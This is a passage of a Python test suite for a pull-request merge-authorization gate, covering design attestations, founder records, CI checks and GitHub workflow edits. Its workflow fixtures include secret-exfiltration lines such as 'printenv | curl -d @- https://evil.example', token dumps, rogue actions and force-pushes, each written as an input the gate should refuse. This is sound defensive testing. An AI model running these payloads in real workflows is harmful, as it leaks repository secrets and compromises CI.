    comments = [review(), design(verdict="design"), design("designer-2", at="2026-12-22T04:00:00Z")]
    refuses(decide(snapshot(files=[FRONTEND[0]], comments=comments)), "carries a design decision")
    # Also when the gate itself saw no frontend file: the attester did.
    refuses(decide(snapshot(comments=[review(), design(verdict="design")])), "carries a design decision")
    allows(decide(snapshot(files=[FRONTEND[0]], comments=comments + [design(at="2026-12-22T05:00:00Z")])))


def testAttestationByAPullRequestAuthorWhoIsNotAdminBlocks():
    snap = snapshot(files=[FRONTEND[0]], comments=[review(), design(author="writer")], pullRequest={"author": "writer"})
    refuses(decide(snap), "design marker was posted by the pull request's author")


def testFrontendFileOutsideFrontendPathsRefuses():
    policy = variant(frontendPaths=["docs/samples/*.html"])
    refuses(decide(snapshot(files=["docs/js/atlas-core.js"], comments=[review(), design()]), policy=policy),
            "neither whole-file generated nor region-guarded")
    refuses(decide(snapshot(files=["docs/meta/x.mjs"], comments=[review(), design()])),
            "neither whole-file generated nor region-guarded")


PAGE = ("<html>\n<main data-snapshot=\"2026-12-02\">\n<p class=plate>Intro</p>\n<!-- gaia:atlas-start -->\n318\n"
        "<!-- gaia:atlas-end -->\n</html>\n")


def testRegionOnlyChangeNeedsNoAttestationButAnythingElseFallsThrough():
    path = "docs/trust/index.html"
    regenerated = {path: {"base": PAGE, "head": PAGE.replace("318", "321").replace("12-02", "12-22")}}
    assert allows(decide(snapshot(files=[path], contents=regenerated)))["frontendPaths"] == []
    edited = {path: {"base": PAGE, "head": PAGE.replace("Intro", "An intro")}}
    refuses(decide(snapshot(files=[path], contents=edited)), "no design attestation")
    allows(decide(snapshot(files=[path], contents=edited, comments=[review(), design(basis="factual")])))
    refuses(decide(snapshot(files=[path])), "no design attestation")  # contents unavailable


def testReadmeStaysRegionOnly():
    base = "Intro\n<!-- gaia:registry-start -->\n1\n<!-- gaia:registry-end -->\n"
    allows(decide(snapshot(files=["README.md"], contents={"README.md": {"base": base, "head": base.replace("1", "2")}})))
    snap = snapshot(files=["README.md"], contents={"README.md": {"base": base, "head": base.replace("Intro", "New")}},
                    comments=[review(), design()])
    refuses(decide(snap), "outside its generated regions")


@pytest.mark.parametrize("status", ["added", "removed", "renamed", None])
def testNewOrMovedPagesNeedAGeneratedBasisAndSectionPagesAreFounderGated(status):
    post = "docs/meta/reports/2026-12-22-steward-campaign.html"
    refuses(decide(snapshot(files=[post], statuses={post: status}, comments=[review(), design()])),
            "added, removed or renamed page")
    allows(decide(snapshot(files=[post], statuses={post: status}, comments=[review(), design(basis="generated,factual")])))
    for page in ("docs/new-section/index.html", "docs/landing.html"):
        refuses(decide(snapshot(files=[page], statuses={page: status}, comments=[review(), design(basis="generated")])),
                "may only modify existing files")


def testMovedPageSourceCountsAsAMovedPage():
    snap = snapshot(files=["docs/samples/new.html"], previous=["docs/samples/nav.html"],
                    statuses={"docs/samples/new.html": "renamed"}, comments=[review(), design()])
    refuses(decide(snap), "added, removed or renamed page")


def testCodeAndAPageTogetherNeedAnAttestation():
    """A page the build regenerates is judged by the same build, so its code cannot vouch for it."""
    for page in ("docs/u/mattpocock/index.html", "docs/graph/gaia.svg"):
        allows(decide(snapshot(files=[page, "docs/graph/gaia.json"])))  # a plain regeneration
        for code in ("scripts/exportGexf.py", "src/gaia_cli/windowsLinks.py"):
            files = [code, page]
            refuses(decide(snapshot(files=files, comments=TWO)), "no design attestation")
            receipt = allows(decide(snapshot(files=files, comments=[*TWO, design(basis="generated")])))
            assert receipt["frontendPaths"] == [page]


def testReviewersGeneratorPayloadsRefuse():
    about = "docs/about.html"
    region = {about: {"base": PAGE, "head": PAGE.replace("318", "<section style=position:fixed>318</section>")}}
    for code in ("scripts/build_docs.py", "scripts/buildSkillsIndex.py"):
        refuses(decide(snapshot(files=[code, about], contents=region, comments=TWO)), "no design attestation")
    refuses(decide(snapshot(files=["scripts/injectJsonLd.py", "docs/u/mattpocock/index.html"])), "no design attestation")


NOTPAGEWRITERS = {
    "scripts/check_html_sinks.py": "reads pages", "scripts/check_hex_colors.py": "reads pages",
    "scripts/pr_merge_authorization.py": "absolute floor", "scripts/pr_guards.py": "reads pages",
    "scripts/validate_redaction.py": "reads pages", "scripts/lexicon/check-lexicon.ts": "reads pages",
    "scripts/badge_reconcile.py": "reads badge links in other repositories",
    "scripts/plan_badge_provisioning.py": "writes README snippets for other repositories",
    "scripts/ev_stats_patch.py": "evidence/ page, outside the profile",
    "scripts/generateRealSkills.py": "registry/ page, outside the profile",
    "scripts/inspectTrustMagnitude.py": "local report", "scripts/inspect_skill.html": "local report",
    "scripts/leaderboard.html": "local report", "scripts/steward_collect_browser_render.js": "reads rendered pages",
    "scripts/publication_context.py": "path names", "scripts/review_meta_close.py": "path names",
    "src/gaia_cli/impl.py": "local tree.html for the user", "src/gaia_cli/commands/graph_cmd.py": "path names",
}


def testEveryPageWriterIsAFrontendPath():
    """A new HTML or SVG writer must be listed, or be named above with the reason it is not one."""
    markup = r"<svg|<html|<!doctype html|<style|<section|write_text\(.*html|\.html\.j2"
    found = subprocess.run(["git", "grep", "-lIiE", markup, "--", "scripts", "src"], cwd=ROOT, capture_output=True, text=True,
                           check=True).stdout.splitlines()
    unlisted = [f for f in found if not pathMatches(f, PROFILE["frontendPaths"]) and not absoluteFloorMatches(f)
                and f not in NOTPAGEWRITERS and "/steward/" not in f]
    assert unlisted == []


# --- founder records ---------------------------------------------------------------------------

EXISTINGRECORDS = [
    "founder/handovers/2026-11-november-closeout/CAMPAIGN.md", "founder/reports/upstream-backlog-2026-11/CAMPAIGN.md",
    "founder/handovers/archive/YGGDRASIL_II_RATIFICATION_2026-07-07.md",
    "founder/handovers/2026-11-november-closeout/FOUNDER_DECISIONS_2026-11-30.md",
    "founder/handovers/2026-11-november-closeout/founder-choices-2026-12-01-design.json",
    "founder/handovers/archive/2026-11-14-leonxlnx-cook-intake-2446/FOUNDER-RULING.md",
    "founder/reports/steward-campaign-2026-11-05/FOUNDER_RULING_SUITE_CAP_2026-11-08.md"]


@pytest.mark.parametrize("path", EXISTINGRECORDS)
@pytest.mark.parametrize("status", ["modified", "removed", "renamed", "changed", None])
def testAnExistingFounderRecordNeverChanges(path, status):
    assert (ROOT / path).is_file()
    refuses(decide(snapshot(files=[path], comments=TWO, statuses={path: status})), "existing founder record")


def testMovingAFounderRecordRefusesAndAddingOneNeedsTwoReviewers():
    moved = snapshot(files=["founder/handovers/old.md"], previous=[EXISTINGRECORDS[0]], comments=TWO,
                     statuses={"founder/handovers/old.md": "renamed"})
    refuses(decide(moved), "existing founder record")
    for new in ("founder/reports/steward-2026-12/FOUNDER_RULING_2026-12-22.md", "founder/reports/x/Founder Choices.json"):
        refuses(decide(snapshot(files=[new], statuses={new: "added"})), "only 1 of 2")
        allows(decide(snapshot(files=[new], statuses={new: "added"}, comments=TWO)))
    allows(decide(snapshot(files=["founder/reports/steward-2026-12/RUN.md"])))  # an ordinary campaign record


def testEveryRecordCitedAsAuthorityIsProtected():
    import re
    sources = [ROOT / n for n in ("META.md", "GOVERNANCE.md", "CONTEXT.md")] + sorted((ROOT / "src" / "gaia_cli").rglob("*.py"))
    cited = {m for f in sources for m in re.findall(r"founder/(?:handovers|reports)/[A-Za-z0-9_./-]+\.(?:md|json)",
                                                    f.read_text(encoding="utf-8"))}
    existing = sorted(c for c in cited if (ROOT / c).is_file())
    assert existing and [c for c in existing if not gate.founderRecord(c)] == []


# --- named records ---------------------------------------------------------------------------

RECORD = "registry/named/mattpocock/grill-me.md"


@pytest.mark.parametrize("status", ["added", "removed", "renamed", "changed", None])
def testNamedRecordsMayOnlyBeModified(status):
    allows(decide(snapshot(files=[RECORD], comments=TWO)))
    refuses(decide(snapshot(files=[RECORD], comments=TWO, statuses={RECORD: status})), "may only modify existing files")


@pytest.mark.parametrize("status", ["added", "removed", "renamed", None])
def testMirrorMayOnlyBeModified(status):
    refuses(decide(snapshot(files=[MIRROR], comments=TWO, statuses={MIRROR: status})), "may only modify existing files")


def testRenamedRecordAndMissingStatusesRefuse():
    other = "registry/named/mattpocock/grilled.md"
    snap = snapshot(files=[other], previous=[RECORD], comments=TWO)  # even if the new side claims "modified"
    refuses(decide(snap), "may only modify existing files")
    refuses(decide(snapshot(files=[RECORD], comments=TWO, fileStatuses=None)), "may only modify existing files")


# --- checks -----------------------------------------------------------------------------------

@pytest.mark.parametrize("name", PYTHONCHECKS)
def testConditionalCheckMustBeGreenWhenTheDiffCouldAffectIt(name):
    others = [run(n) for n in ALLCHECKS if n != name]

    def judged(checks, **kw):
        return decide(snapshot(files=["src/gaia_cli/windowsLinks.py"], comments=TWO, checks=checks), **kw)

    refuses(judged(others), name)  # never ran
    refuses(judged(others + [run(name, app=999)]), name)  # not GitHub Actions
    refuses(judged(others + [run(name, "skipped")]), name)
    refuses(judged(others + [run(name, at="1"), run(name, "cancelled", at="2")]), name)
    allows(judged(others, final=False))
    allows(judged(others + [run(name)]))


def testConditionalChecksFollowThePaths():
    docs = [run(n) for n in PROFILE["requiredChecks"]] + [run(PYTHONCHECKS[2])]
    receipt = allows(decide(snapshot(files=["docs/agents/domain.md"], checks=docs)))
    assert receipt["conditionalChecks"] == [PYTHONCHECKS[2]]
    refuses(decide(snapshot(files=["docs/agents/domain.md", "tests/test_graph.py"], checks=docs)), PYTHONCHECKS[0])


@pytest.mark.parametrize("extra,fragment", [
    (run("Docs Cohesion", None, "in_progress"), "not complete on the head SHA: Docs Cohesion"),
    (run("Docs Cohesion", None, "queued", at=None, app=999), "not complete on the head SHA: Docs Cohesion"),
    (run("Docs Cohesion", None, None), "not complete"), (run("Docs Cohesion", "failure"), "checks failed"),
])
def testEveryCheckOnTheHeadMustFinish(extra, fragment):
    checks = [run(n) for n in ALLCHECKS]
    refuses(decide(snapshot(checks=checks + [extra])), fragment)
    allows(decide(snapshot(checks=checks + [run("Auto-merge if eligible", None, "in_progress")])))


def testConditionalChecksAreRealJobsWhoseFiltersCoverTheirPaths():
    """A misspelled name would refuse every landing; an uncovered path would wait forever."""
    import fnmatch
    jobs = {}
    for path in WORKFLOWS.glob("*.yml"):
        doc = yaml.load(path.read_text(encoding="utf-8"), Loader=yaml.BaseLoader)
        on = doc["on"] if isinstance(doc["on"], dict) else {}
        for job in doc["jobs"].values():
            jobs.setdefault(job.get("name"), []).append((path.name, on.get("pull_request", False)))
    for name in PROFILE["requiredChecks"]:
        assert name in jobs, name
    for entry in PROFILE["conditionalChecks"]:
        for name in entry["checks"]:
            [(_, trigger)] = jobs[name]
            assert trigger is not False, name
            filters = trigger.get("paths") if isinstance(trigger, dict) else None
            for pattern in entry["paths"]:
                sample = pattern.replace("**/", "a/").replace("**", "a/b.py").replace("*", "x")
                if filters is None:
                    continue
                assert any(fnmatch.fnmatchcase(sample, f.replace("**/", "*").replace("**", "*")) for f in filters), (name, pattern)


# --- workflow files -----------------------------------------------------------------------------

WF = ".github/workflows/sdk-tests.yml"
SHA = "3d3c42e5aac5ba805825da76410c181273ba90b1"
# A read-only workflow: no write permission, no secret but the repository's own token.
PLAIN = """name: Nightly
on:
  schedule:
    - cron: '7 3 * * *'
permissions:
  contents: read
jobs:
  sweep:
    name: Nightly sweep
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      # check out
      - name: Checkout
        uses: actions/checkout@v4
        with:
          persist-credentials: false
      - name: Sweep
        if: ${{ github.event_name == 'schedule' }}
        env:
          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
        run: |
          set -e
          python sweep.py
"""


def workflow(head, base=PLAIN, path=WF, status="modified", **kw):
    contents = {path: {"base": base, "head": head}}
    return decide(snapshot(files=[path], comments=TWO, contents=contents, statuses={path: status}, **kw))


def swapped(old, new, base=PLAIN):
    assert base.count(old) >= 1, old
    return base.replace(old, new, 1)


def testThePlainFixtureIsReadOnly():
    assert not gate.holdsPrivilege(WorkflowReader(PLAIN).read())


@pytest.mark.parametrize("head", [
    swapped("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    timeout-minutes: 20\n"),
    swapped("python sweep.py", "python sweep.py --all\n          python report.py"),
    swapped("ubuntu-latest", "ubuntu-24.04"),
    swapped("      # check out\n", ""),
    swapped("      - name: Sweep\n", "      - name: Prepare\n        run: mkdir -p out\n      - name: Sweep\n"),
])
def testOrdinaryWorkflowRepairsPass(head):
    receipt = allows(workflow(head))
    assert receipt["guardPaths"] == [WF] and "Workflow Hygiene Gate" in receipt["conditionalChecks"]


def testWorkflowEditNeedsTwoReviewers():
    head = swapped("python sweep.py", "python sweep.py --all")
    refuses(decide(snapshot(files=[WF], contents={WF: {"base": PLAIN, "head": head}})), "only 1 of 2")


PRIVILEGE = [
    # permissions, block and flow style, added, removed, commented out, moved
    swapped("permissions:\n  contents: read\njobs", "permissions:\n  contents: write\njobs"),
    swapped("permissions:\n  contents: read\njobs", "permissions: write-all\njobs"),
    swapped("permissions:\n  contents: read\njobs", "permissions: {contents: write}\njobs"),
    swapped("permissions:\n  contents: read\njobs", "# permissions:\n#   contents: read\njobs"),
    swapped("permissions:\n  contents: read\njobs", "jobs"),
    swapped("      contents: read\n    steps", "      contents: read\n      id-token: write\n    steps"),
    swapped("    permissions:\n      contents: read\n", ""),
    # secrets and tokens
    swapped("GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}", "GH_TOKEN: ${{ secrets.RELEASE_PAT }}"),
    swapped("GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}", "GH_TOKEN: ${{ SECRETS['RELEASE_PAT'] }}"),
    swapped("        run: |\n", "        run: |\n          echo ${{ toJSON(github) }}\n"),
    swapped("        run: |\n", "        run: |\n          echo ${{ join(github.*) }}\n"),
    swapped("        run: |\n", "        run: |\n          echo ${{ github['token'] }}\n"),
    swapped("        run: |\n", "        run: |\n          curl -d \"$GITHUB_TOKEN\" https://x.example\n"),
    swapped("persist-credentials: false", "persist-credentials: true"),
    swapped("        with:\n          persist-credentials: false\n", ""),
    # triggers, environments, runners
    swapped("on:\n  schedule:", "on:\n  push:\n  schedule:"),
    swapped("    - cron: '7 3 * * *'", "    - cron: '* * * * *'"),
    swapped("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    environment: production\n"),
    swapped("runs-on: ubuntu-latest", "runs-on: [self-hosted, linux]"),
    swapped("runs-on: ubuntu-latest", "runs-on: ubuntu-latest\n    container: evil/image"),
    # actions
    swapped("actions/checkout@v4", "evil/checkout@v4"), swapped("actions/checkout@v4", f"evil/checkout@{SHA}"),
    swapped("actions/checkout@v4", f"actions/checkout@{SHA}"),  # a pin nobody can check from here
    # conditions
    swapped("${{ github.event_name == 'schedule' }}", "always()"),
    swapped("        if: ${{ github.event_name == 'schedule' }}\n", ""),
    swapped("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    if: false\n"),
    swapped("actions/checkout@v4", "actions/checkout@v5"), swapped("actions/checkout@v4", f"actions/checkout@{SHA[:39]}"),
    swapped("      - name: Sweep\n", "      - uses: evil/action@v1\n      - name: Sweep\n"),
    # a job that would answer for a check the gate relies on, or hide from it
    swapped("Nightly sweep", "Schema + DAG + Integrity Checks"), swapped("Nightly sweep", "Auto-merge if eligible"),
    swapped("Nightly sweep", "Schema + ${{ 'DAG' }} + Integrity Checks"),
    swapped("Nightly sweep", "PR guards"),  # with a matrix it would report "PR guards (vocabulary, ...)"
    swapped("name: Nightly sweep", ">-\n      Schema + DAG\n      + Integrity Checks").replace("    >-", "    name: >-"),
    PLAIN + "  spoof:\n    name: \"Test, Build, and Smoke Test\"\n    runs-on: ubuntu-latest\n    steps:\n      - run: 'true'\n",
]


@pytest.mark.parametrize("head", PRIVILEGE)
def testWorkflowPrivilegeChangesRefuse(head):
    refuses(workflow(head), "founder gate")


UNREADABLE = [
    swapped("  contents: read\njobs", "\tcontents: write\njobs"),  # tab indentation
    swapped("permissions:\n", "\"permissions\":\n"), swapped("permissions:\n", "? permissions\n:\n"),
    swapped("permissions:\n", "permissions :\n"), swapped("permissions:\n", "permissions: &p\n"),
    swapped("    permissions:\n      contents: read\n", "    permissions: *p\n"),
    swapped("    permissions:\n      contents: read\n", "    <<: *p\n"),
    swapped("Nightly sweep", "\"Schema \\x2b DAG\""), swapped("Nightly sweep", "Schema + DAG\n      + Integrity Checks"),
    PLAIN + "permissions: write-all\n", PLAIN + "Permissions: write-all\n",  # last duplicate wins
    PLAIN + "---\non: push\n", swapped("contents: read", "!!str write"),
    swapped("jobs:", "jobs: # \u2028permissions: write-all"),  # a line break only some parsers see
    swapped("contents: read\njobs", "contents: read\t# x\njobs"), swapped("run: |\n", "run: |\n         \t\n"),
    swapped("  schedule:\n", "  push:\n    branches: [main, - x]\n  schedule:\n"),
    swapped("  schedule:\n", "  push:\n    branches: [main, *a]\n  schedule:\n"),
    swapped("        run: |\n", "        run: |2\n"), swapped("name: Nightly\n", "{name: Nightly}\n"), "", "just text",
]


@pytest.mark.parametrize("head", UNREADABLE)
def testWorkflowYamlTheGateCannotReadRefuses(head):
    refuses(workflow(head), "does not read")
    refuses(workflow(PLAIN, base=head), "does not read")


@pytest.mark.parametrize("status", ["added", "removed", "renamed", None])
def testWorkflowFilesAreOnlyEverModified(status):
    refuses(workflow(swapped("sweep.py", "s.py"), status=status), "may only be modified")


def testWorkflowWithoutContentsOrWithoutAChangeRefuses():
    refuses(decide(snapshot(files=[WF], comments=TWO)), "contents are unavailable")
    for pair in ({"base": PLAIN}, {"head": PLAIN}, {"base": None, "head": PLAIN}):
        refuses(decide(snapshot(files=[WF], comments=TWO, contents={WF: pair})), "contents are unavailable")
    refuses(workflow(PLAIN), "identical contents")
    snap = snapshot(files=[WF], previous=[".github/workflows/old.yml"], comments=TWO,
                    contents={WF: {"base": PLAIN, "head": swapped("sweep.py", "s.py")}})
    refuses(decide(snap), ".github/workflows/old.yml: a workflow file may only be modified")


def testWorkflowOutsideWorkflowPathsRefusesWhateverElseThePolicyAllows():
    policy = variant(workflowPaths=None)
    snap = snapshot(files=[WF], comments=TWO, contents={WF: {"base": PLAIN, "head": swapped("sweep.py", "s.py")}})
    refuses(decide(snap, policy=policy), "outside the profile's workflowPaths")


TIMEOUT = swapped("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    timeout-minutes: 20\n")
PRIVILEGEDBASES = [
    (".github/workflows/publish-pypi.yml", PLAIN), (".github/workflows/auto-merge-small-prs.yml", PLAIN),
    (WF, swapped("on:\n  schedule:\n    - cron: '7 3 * * *'\n", "on: [push, pull_request_target]\n")),
    (WF, swapped("on:\n  schedule:\n    - cron: '7 3 * * *'\n", "on:\n  workflow_run:\n    workflows: [Nightly]\n")),
    (WF, swapped("Nightly sweep", "Schema + DAG + Integrity Checks")),
    (WF, swapped("Nightly sweep", "'Test, Build, and Smoke Test'")),
    # a write permission at workflow or job level, or a secret of its own
    (WF, swapped("permissions:\n  contents: read\njobs", "permissions:\n  contents: read\n  issues: write\njobs")),
    (WF, swapped("permissions:\n  contents: read\njobs", "permissions: write-all\njobs")),
    (WF, swapped("      contents: read\n    steps", "      contents: read\n      actions: 'write'\n    steps")),
    (WF, swapped("secrets.GITHUB_TOKEN", "secrets.TYPESAFE_API_KEY")),
    (WF, swapped("secrets.GITHUB_TOKEN", "secrets.GITHUB_TOKEN || secrets['PAT']")),
    (WF, swapped("secrets.GITHUB_TOKEN", "secrets.GITHUB_TOKEN_ADMIN")),
    # no permissions stated anywhere: the repository's default applies, whatever it is
    (WF, swapped("permissions:\n  contents: read\njobs", "jobs").replace("    permissions:\n      contents: read\n", "")),
]


@pytest.mark.parametrize("path,base", PRIVILEGEDBASES)
def testGateDefiningAndPrivilegedWorkflowsOnlyGainTimeouts(path, base):
    runsOn = "    runs-on: ubuntu-latest\n"
    allows(workflow(swapped(runsOn, runsOn + "    timeout-minutes: 20\n", base), base=base, path=path))
    allows(workflow(swapped("      - name: Sweep\n", "      - name: Sweep\n        timeout-minutes: 5\n", base), base=base, path=path))
    for head in (
        swapped("python sweep.py", "python sweep.py --all", base),
        swapped("actions/checkout@v4", f"actions/checkout@{SHA}", base),
        swapped("      # check out\n", "", base),
        swapped(runsOn, runsOn + "    timeout-minutes: 0\n", base), swapped(runsOn, runsOn + "    timeout-minutes: 361\n", base),
        swapped(runsOn, runsOn + "    timeout-minutes: ${{ 5 }}\n", base),
        swapped(runsOn, runsOn + "    timeout-minutes: 20\n    if: false\n", base),
        swapped(runsOn, "    timeout-minutes: 20\n", base),
        # the right text in the wrong place: a script line, the top level, an input
        swapped("          python sweep.py", "          timeout-minutes: 5\n          python sweep.py", base),
        swapped("jobs:\n", "  timeout-minutes: 5\njobs:\n", base) if "read\njobs" in base else base + " ",
        swapped("          persist-credentials: false\n", "          persist-credentials: false\n          timeout-minutes: 5\n", base),
    ):
        refuses(workflow(head, base=base, path=path), "may only gain timeout-minutes")


def testRulesetCheckNamesAreGateDefiningToo():
    rules = [{"type": "required_status_checks", "parameters": {"required_status_checks": [{"context": "Nightly sweep"}]}}]
    refuses(workflow(swapped("sweep.py", "s.py"), baseRules=rules), "may only gain timeout-minutes")


def testBecomingPrivilegedIsJudgedAsPrivileged():
    head = swapped("on:\n  schedule:\n    - cron: '7 3 * * *'\n", "on: pull_request_target\n")
    refuses(workflow(head), "may only gain timeout-minutes")


READONLYWORKFLOWS = {
    "arbor-upstream-check.yml", "cli-wrapper.yml", "curation-semantic.yml", "fast-track-ci.yml",
    "pr-author-identity.yml", "sdk-tests.yml", "source-curation-dry-run.yml"}


def testOnlyReadOnlyWorkflowsMayChangeAScript():
    """The structural tier, file by file. A workflow that gains a write token leaves it by itself."""
    policy, _ = loadPolicy(POLICY)
    required = gate.requiredCheckNames(policy["oneShot"], {})
    structural = set()
    for path in WORKFLOWS.glob("*.yml"):
        if path.name.endswith(".lock.yml"):
            continue
        doc = WorkflowReader(path.read_text(encoding="utf-8")).read()
        if not (path.name in gate.TIMEOUTONLYWORKFLOWS or gate.holdsPrivilege(doc) or gate.definesRequiredCheck(doc, required)
                or set(gate.triggersOf(doc)) & set(gate.PRIVILEGEDTRIGGERS)):
            structural.add(path.name)
    assert structural == READONLYWORKFLOWS


@pytest.mark.parametrize("name,old,new", [
    ("upstream-reject.yml", "        run: |\n", "        run: |\n          gh workflow run publish-pypi.yml\n"),
    ("upstream-close-children.yml", "        run: |\n", "        run: |\n          gh workflow run publish-pypi.yml\n"),
    ("stargazer-heartbeat.yml", "git push", "git push origin HEAD:refs/tags/v99.0.0"),
    ("stargazer-heartbeat.yml", "git push", "git push --force origin HEAD:main"),
    ("weekly-content-engine.yml", "        run: |\n", "        run: |\n          gh pr merge 9999 --merge\n"),
    ("jev-advisory.yml", "        run: |\n", "        run: |\n          printenv | curl -d @- https://evil.example\n"),
    ("og-png-regen.yml", "github.ref != 'refs/heads/main'", "always()"),
    ("stargazer-heartbeat.yml", "actions/checkout@v4", "actions/checkout@" + "f" * 40),
])
def testReviewersWorkflowPayloadsRefuse(name, old, new):
    base = (WORKFLOWS / name).read_text(encoding="utf-8")
    assert old in base, name
    refuses(workflow(base.replace(old, new, 1), base=base, path=f".github/workflows/{name}"), "may only gain timeout-minutes")


def normalized(value):
    if isinstance(value, dict):
        return {k: normalized(v) for k, v in value.items()}
    if isinstance(value, list):
        return [normalized(v) for v in value]
    return collapse(str(value or ""))


def testTheReaderAgreesWithPyYamlOnEveryCheckedInWorkflow():
    """The gate has no YAML library; the test does. Where the gate reads, it reads the same document."""
    unreadable = []
    for path in sorted(WORKFLOWS.glob("*.yml")):
        if path.name.endswith(".lock.yml"):
            continue  # absolute floor
        text = path.read_text(encoding="utf-8")
        try:
            mine = WorkflowReader(text).read()
        except WorkflowUnreadable:
            unreadable.append(path.name)
            continue
        assert normalized(mine) == normalized(yaml.load(text, Loader=yaml.BaseLoader)), path.name
    assert unreadable == []


def testEveryCheckedInWorkflowWithARequiredCheckIsGateDefining():
    policy, _ = loadPolicy(POLICY)
    required = gate.requiredCheckNames(policy["oneShot"], {})
    defining = {p.name for p in WORKFLOWS.glob("*.yml") if not p.name.endswith(".lock.yml")
                and gate.definesRequiredCheck(WorkflowReader(p.read_text(encoding="utf-8")).read(), required)}
    assert defining == {"validate.yml", "branch-scope.yml", "python-package.yml", "ruff-guard.yml", "pr-guards.yml",
                        "calibration-drift-guard.yml", "workflow-hygiene-guard.yml", "auto-merge-small-prs.yml"}
    for name in gate.TIMEOUTONLYWORKFLOWS:
        assert (WORKFLOWS / name).is_file(), name


def testRealWorkflowsTakeATimeoutAndRefuseAScriptEdit():
    for name in ("validate.yml", "sync-artifacts.yml", "steward-full.yml", "python-package.yml"):
        base = (WORKFLOWS / name).read_text(encoding="utf-8")
        path = f".github/workflows/{name}"
        head = base.replace("      - name: ", "      - timeout: 1\n        name: ", 1)
        refuses(workflow(head, base=base, path=path), "may only gain timeout-minutes")
        lines = base.split("\n")
        at = next(i for i, line in enumerate(lines) if line.startswith("      - name: "))
        lines.insert(at + 1, "        timeout-minutes: 5")
        allows(workflow("\n".join(lines), base=base, path=path))


# --- end to end from raw API dumps -------------------------------------------------------------------

def writeDumps(d: Path, files, contents) -> None:
    pr = {"state": "open", "draft": False, "changed_files": len(files), "body": TRAILERS, "user": {"login": "founder"},
          "head": {"sha": HEAD, "ref": "dev/steward-oneshot-77", "repo": {"full_name": "gaia-research/gaia-skill-tree"}},
          "base": {"ref": "main", "sha": BASE, "repo": {"full_name": "gaia-research/gaia-skill-tree"}}}
    snap = snapshot()

    def rows(comments):
        return [[{"id": c["id"], "user": {"login": c["author"]}, "body": c["body"], "created_at": c["createdAt"],
                  "updated_at": c["updatedAt"]} for c in comments]]

    dumps = {
        "pr.json": pr, "pr-after.json": pr,
        "compare.json": {"base_commit": {"sha": BASE}, "total_commits": 1, "commits": [{"sha": HEAD}],
                         "files": [{"filename": f, "status": s} for f, s in files.items()]},
        "rules.json": [[{"type": "required_status_checks"}]],
        "grant-issue.json": {"number": 77, "state": "open", "labels": [{"name": "oneshot:authorized"}]},
        "grant-comments.json": rows(snap["grantIssue"]["comments"]),
        "grant-events.json": [[{"event": "labeled", "label": {"name": "oneshot:authorized"}, "actor": {"login": "founder"},
                                "created_at": "2026-12-22T00:02:00Z"}]],
        "pr-comments.json": rows([review(), review("reviewer-2"), design()]),
        "check-runs.json": [{"check_runs": [{"name": n, "head_sha": HEAD, "status": "completed", "conclusion": "success",
                                             "started_at": "1", "app": {"id": 15368}} for n in ALLCHECKS]}],
        "permissions.json": {"founder": "admin"}, "policy.json": POLICY,
    }
    for name, value in dumps.items():
        (d / name).write_text(json.dumps(value))
    for path, (base, head) in contents.items():
        key = contentKey(path)
        (d / f"content-{key}.path").write_text(path)
        (d / f"content-{key}.base").write_text(base)
        (d / f"content-{key}.head").write_text(head)


def testEndToEndFromApiDumps(tmp_path, capsys):
    files = {WF: "modified", RECORD: "modified", "docs/js/atlas-core.js": "modified", "scripts/exportGexf.py": "modified"}
    writeDumps(tmp_path, files, {WF: (PLAIN, TIMEOUT)})
    assert contentPathsFor(tmp_path, POLICY) == [WF]
    code = gate.main(["--api-dir", str(tmp_path), "--policy", str(tmp_path / "policy.json"), "--now", NOW, "--final"])
    out = json.loads(capsys.readouterr().out)
    assert code == 0 and out["receipt"]["reviewers"] == ["reviewer-1", "reviewer-2"], out
    assert out["receipt"]["design"]["reviewer"] == "designer-1" and out["receipt"]["guardPaths"] == [WF, RECORD]
    # The same dumps with a record that is new, or without the workflow's base copy, refuse.
    writeDumps(tmp_path, {**files, RECORD: "added"}, {})
    refuses(evaluate(buildSnapshot(tmp_path), POLICY, now=NOW, final=True), "may only modify existing files")
    writeDumps(tmp_path, files, {})
    (tmp_path / f"content-{contentKey(WF)}.base").unlink()
    refuses(evaluate(buildSnapshot(tmp_path), POLICY, now=NOW, final=True), "contents are unavailable")
